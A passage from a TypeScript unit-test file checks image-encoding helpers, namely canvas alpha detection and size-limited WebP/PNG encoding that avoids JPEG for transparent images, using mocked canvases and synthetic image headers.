      const nearOpaqueCanvas = createRgbaSurface(
        64,
        64,
        () => [100, 100, 100, 252],
        true
      ) as unknown as HTMLCanvasElement;
      expect(detectCanvasAlphaFast(nearOpaqueCanvas)).toBe(false);

      // Explicit headerHasAlpha = false short-circuits O(1) to false
      expect(detectCanvasAlphaFast(cutoutCanvas, false)).toBe(false);

      // VETO-S3-12: caller's scene canvas NEVER had willReadFrequently requested!
      expect(callerWillReadFrequentlyCalled).toBe(false);
    } finally {
      if (prevDocument === undefined) {
        delete (globalThis as { document?: unknown }).document;
      } else {
        (globalThis as { document?: unknown }).document = prevDocument;
      }
    }
  });

  it('NEVER falls back to image/jpeg when hasAlpha === true — even under >3.8 MB high-entropy pressure — and enforces <= 3,800,000 B', async () => {
    const requestedMimes: string[] = [];
    const prevDocument = (globalThis as { document?: unknown }).document;

    function createEntropyCanvas(initW = 300, initH = 150): HTMLCanvasElement {
      const state = { width: initW, height: initH };
      const ctx = {
        clearRect: () => {},
        drawImage: () => {},
        getImageData: (_x: number, _y: number, sw: number, sh: number) => {
          const data = new Uint8ClampedArray(sw * sh * 4);
          for (let i = 0; i < sw * sh; i++) {
            data[i * 4 + 3] = i % 2 === 0 ? 0 : 255;
          }
          return { data, width: sw, height: sh };
        },
      };

      const canvasObj = {
        get width() {
          return state.width;
        },
        set width(v: number) {
          state.width = v;
        },
        get height() {
          return state.height;
        },
        set height(v: number) {
          state.height = v;
        },
        getContext: (kind: string) => (kind === '2d' ? ctx : null),
        toBlob: (cb: BlobCallback, mime = 'image/png', quality?: number) => {
          requestedMimes.push(mime);
          if (state.width <= 0 || state.height <= 0) {
            cb(null);
            return;
          }
          const pixels = state.width * state.height;
          const qFactor = typeof quality === 'number' ? Math.max(0.35, quality) : 1.0;

          if (mime === 'image/webp') {
            const targetSize = Math.max(64, Math.round(pixels * 1.8 * qFactor));
            const header = buildWebpVp8xBytes(state.width, state.height, true);
            const padded = new Uint8Array(Math.max(header.byteLength, targetSize));
            padded.set(header, 0);
            writeU32LE(padded, 4, padded.byteLength - 8);
            cb(makeBlob(padded, 'image/webp'));
            return;
          }

          if (mime === 'image/png') {
            const targetSize = Math.max(128, Math.round(pixels * 2.2));
            const validBase = buildFakeDimensionPngHeader(state.width, state.height, 6);
            const padded = new Uint8Array(Math.max(validBase.byteLength, targetSize));
            padded.set(validBase, 0);
            cb(makeBlob(padded, 'image/png'));
            return;
          }

          const jpeg = buildJpegBytes({ width: state.width, height: state.height });
          cb(makeBlob(jpeg, 'image/jpeg'));
        },
      };

      return canvasObj as unknown as HTMLCanvasElement;
    }

    (globalThis as { document?: unknown }).document = {
      createElement: (tag: string) => {
        if (tag === 'canvas') return createEntropyCanvas(1, 1);
        throw new Error(`Unexpected tag: ${tag}`);
      },
    };

    try {
      const sourceCanvas = createEntropyCanvas(2048, 2048);
      const encoded = await encodeCanvasToCloudSafeBlob(sourceCanvas, {
        hasAlpha: true,
        maxBytes: DEFAULT_CLOUD_SAFE_MAX_BYTES,
      });

      expect(requestedMimes).not.toContain('image/jpeg');
      expect(encoded.mime).not.toBe('image/jpeg');
      expect(['image/webp', 'image/png']).toContain(encoded.mime);

      expect(encoded.hasAlpha).toBe(true);
      expect(encoded.blob.size).toBeLessThanOrEqual(DEFAULT_CLOUD_SAFE_MAX_BYTES);
      expect(encoded.width).toBeLessThan(2048);

      const verified = await sniffAndValidateImageHeader(encoded.blob);
      expect(verified.hasAlpha).toBe(true);
      expect(verified.mime).toBe(encoded.mime);
    } finally {
      if (prevDocument === undefined) {
        delete (globalThis as { document?: unknown }).document;
      } else {
        (globalThis as { document?: unknown }).document = prevDocument;
      }
    }
  });
});
